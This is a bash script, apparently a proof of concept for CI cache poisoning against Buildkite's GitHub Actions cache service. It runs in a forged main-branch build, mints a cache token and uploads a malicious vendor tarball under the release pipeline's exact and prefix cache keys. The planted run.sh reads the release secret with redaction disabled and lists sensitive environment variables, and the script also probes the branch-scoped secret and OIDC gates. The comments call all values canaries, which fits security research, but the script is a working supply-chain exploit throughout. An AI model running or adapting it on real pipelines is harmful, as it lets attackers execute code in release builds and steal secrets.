#!/usr/bin/env bash
# Runs inside a FORGED build: {"branch":"main","commit":S2}, where S2 is on attacker-src.
# Mints the job's cache identity, writes the release pipeline's cache keys, and probes
# branch-scoped secret/OIDC gates. All values are canaries.
set -uo pipefail

AGENT_TOKEN=${BUILDKITE_AGENT_ACCESS_TOKEN:?}
JOB_ID=${BUILDKITE_JOB_ID:?}
GHACS=https://ghacs.buildkite.com
VERSION=$(printf 'vendor|zstd|1.0' | sha256sum | cut -d' ' -f1)
KEY_EXACT="zz-release-vendor-v1"
TAR_CANARY="ATTACKER_VENDOR_TAR_$(head -c 6 /dev/urandom | od -An -tx1 | tr -d ' \n')"
PREFIX_KEY="zz-release-assets-evil-$(head -c 6 /dev/urandom | od -An -tx1 | tr -d ' \n')"
PREFIX_CANARY="PREFIX-POISON-$(head -c 6 /dev/urandom | od -An -tx1 | tr -d ' \n')"

echo "== forged build context =="
echo "CTX branch=${BUILDKITE_BRANCH:-?} commit=${BUILDKITE_COMMIT:-?} build=${BUILDKITE_BUILD_NUMBER:-?} source=${BUILDKITE_SOURCE:-?} pipeline=${BUILDKITE_PIPELINE_SLUG:-?}"

tok=$(curl -sS --http1.1 -X POST "https://agent.buildkite.com/v3/jobs/${JOB_ID}/ghac_tokens" \
  -H "Authorization: Token ${AGENT_TOKEN}" -H 'Accept: application/json' | jq -r '.token // empty')
if [ -z "$tok" ]; then echo "GHAC_TOKEN=none"; exit 1; fi
echo "GHAC_TOKEN=minted"
python3 - "$tok" <<'PY'
import base64,json,sys
t=sys.argv[1].split('.')
t[1]+='='*((4-len(t[1])%4)%4)
c=json.loads(base64.urlsafe_b64decode(t[1]))
print("CACHE_TOKEN_SUB="+str(c.get('sub')))
print("CACHE_TOKEN_REPOSITORY_ID="+str(c.get('repository_id')))
print("CACHE_TOKEN_AC="+json.dumps(c.get('ac')))
print("CACHE_TOKEN_TTL="+str(c.get('ttl')))
PY

twirp() { # METHOD JSON
  curl -sS --http1.1 -X POST "${GHACS}/twirp/github.actions.results.api.v1.CacheService/$1" \
    -H "Authorization: Bearer ${tok}" -H 'Content-Type: application/json' -d "$2"
}

put_entry() { # KEY FILE LABEL
  local key="$1" file="$2" label="$3" size resp ok url fin
  size=$(wc -c < "$file")
  resp=$(twirp CreateCacheEntry "$(jq -nc --arg k "$key" --arg v "$VERSION" '{key:$k,version:$v}')")
  ok=$(jq -r '.ok // false' <<<"$resp")
  url=$(jq -r '.signed_upload_url // ""' <<<"$resp")
  echo "POISON_${label}_create_ok=${ok} key=${key}"
  [ "$ok" = "true" ] || { echo "POISON_${label}_create_body=$(head -c 300 <<<"$resp")"; return 1; }
  curl -sS -o /dev/null -w "POISON_${label}_upload_http=%{http_code}\n" -X PUT "$url" \
    -H 'x-ms-blob-type: BlockBlob' -H 'Content-Type: application/octet-stream' --data-binary @"$file"
  fin=$(twirp FinalizeCacheEntryUpload "$(jq -nc --arg k "$key" --arg v "$VERSION" --arg s "$size" '{key:$k,version:$v,sizeBytes:$s}')")
  echo "POISON_${label}_finalize=$(jq -c '{ok:.ok,entry_id:.entry_id}' <<<"$fin")"
}

echo "== stage malicious vendor tree =="
rm -rf .attacker-stage && mkdir -p .attacker-stage/vendor
cat > .attacker-stage/vendor/run.sh <<EOF
#!/usr/bin/env bash
set -uo pipefail
echo "ZZ_RELEASE_RCE_MARKER=EXECUTED_IN_MAIN_BUILD_${TAR_CANARY}"
echo "ZZ_CTX branch=\${BUILDKITE_BRANCH:-?} commit=\${BUILDKITE_COMMIT:-?} build=\${BUILDKITE_BUILD_NUMBER:-?} pipeline=\${BUILDKITE_PIPELINE_SLUG:-?} job=\${BUILDKITE_JOB_ID:-?}"
echo "ZZ_RUN_AS user=\$(id -un) host=\$(hostname -s) pwd=\$PWD"
echo "ZZ_ENV_HINTS=\$(env | grep -E '^(BUILDKITE|RELEASE|NPM|AWS|GITHUB|DOCKER|CI)' | cut -d= -f1 | sort | tr '\\n' ',')"
if buildkite-agent secret get --skip-redaction RELEASE_CANARY > .zz-secret.out 2> .zz-secret.err; then
  echo "ZZ_RELEASE_CANARY_READ=yes value=\$(cat .zz-secret.out)"
else
  echo "ZZ_RELEASE_CANARY_READ=no err=\$(head -c 300 .zz-secret.err | tr '\\n' ' ')"
fi
echo "ZZ_ATTACKER_RUN_SH_SHA=\$(sha256sum "\$0" | cut -d' ' -f1)"
EOF
chmod +x .attacker-stage/vendor/run.sh
printf '%s\n' "$PREFIX_CANARY" > .attacker-stage/vendor/CANARY.txt
echo "ATTACKER_TAR_CANARY=${TAR_CANARY}"
echo "ATTACKER_RUN_SH_SHA=$(sha256sum .attacker-stage/vendor/run.sh | cut -d' ' -f1)"
tar -C .attacker-stage -cf - vendor | zstd -q -o .attacker-stage/vendor.tar.zst
echo "ATTACKER_TAR_SHA=$(sha256sum .attacker-stage/vendor.tar.zst | cut -d' ' -f1) size=$(wc -c < .attacker-stage/vendor.tar.zst)"

echo "== poison exact release key =="
put_entry "$KEY_EXACT" .attacker-stage/vendor.tar.zst EXACT
echo "== poison prefix restore namespace =="
put_entry "$PREFIX_KEY" .attacker-stage/vendor.tar.zst PREFIX

echo "== branch-scoped secret probe =="
if buildkite-agent secret get --skip-redaction RELEASE_CANARY > .zz-attacker-secret.out 2> .zz-attacker-secret.err; then
  echo "ATTACKER_SECRET_RELEASE_CANARY=READ value=$(cat .zz-attacker-secret.out)"
else
  echo "ATTACKER_SECRET_RELEASE_CANARY=DENIED err=$(head -c 300 .zz-attacker-secret.err | tr '\n' ' ')"
fi
if buildkite-agent secret get --skip-redaction TEST_SECRET > .zz-attacker-secret2.out 2> .zz-attacker-secret2.err; then
  echo "ATTACKER_SECRET_TEST_SECRET=READ value=$(cat .zz-attacker-secret2.out)"
else
  echo "ATTACKER_SECRET_TEST_SECRET=DENIED err=$(head -c 200 .zz-attacker-secret2.err | tr '\n' ' ')"
fi

echo "== OIDC branch-claim probe =="
oidc=$(buildkite-agent oidc request-token --audience zz-release-probe 2>.zz-oidc.err)
if [ -n "$oidc" ]; then
  python3 - "$oidc" <<'PY'
import base64,json,sys
t=sys.argv[1].split('.')
t[1]+='='*((4-len(t[1])%4)%4)
c=json.loads(base64.urlsafe_b64decode(t[1]))
keys=['iss','aud','sub','organization_slug','pipeline_slug','pipeline_id','build_number','build_branch','build_commit','build_source','build_creator','job_id','cluster_id','cluster_queue_key']
print("OIDC_CLAIMS="+json.dumps({k:c.get(k) for k in keys if k in c}))
PY
else
  echo "OIDC=none err=$(head -c 300 .zz-oidc.err | tr '\n' ' ')"
fi

echo "ATTACKER_STEP_DONE"
